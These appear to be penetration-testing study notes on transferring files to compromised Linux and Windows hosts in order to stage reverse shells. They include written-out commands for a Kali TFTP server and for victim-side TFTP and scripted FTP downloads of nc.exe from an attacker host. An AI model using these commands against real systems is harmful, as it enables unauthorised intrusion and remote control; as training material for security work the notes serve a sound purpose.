## 1. Goals
* To use legitimate administrative tools
* To upload reverse shell code to victim 

## 2. Linux victims
* To use pre-installed netcat, curl or wget

## 3. Windows victims
### 3.1 Use TFTP to transfer files 
* Pre-installed: Up to WinXP, 2003 
* UDP port 69.
* Need to install: Win7 and 2008 and above

In attacker, to install TFTP server in Kali
* mkdir /tftp
* atftpd --daemon --port 69 /tftp
* cp /usr/share/windows-binaries/nc.exe /tftp/

In victim, to get files from attacker 
* tftp -i Attacker_ip get nc.exe

### 3.2 Use FTP to transfer files 
* Default in most of Windows. But in interactive mode!
* Must use ftp -s:file_containing_ftp_commands

In victim PC, use "echo" to create a file with FTP commands
* echo open attacker_ip 21> ftp.txt
* echo USER ftp_user >> ftp.txt
* echo ftp>> ftp.txt
* echo bin >> ftp.txt
* echo GET nc.exe >> ftp.txt
* echo bye >> ftp.txt
* ftp -v -n -s:ftp.txt

### 3.3 Use VBScript to transfer files

### 3.4 Use PowerShell to transfer files

### 3.5 Use debug.exe to transfer files
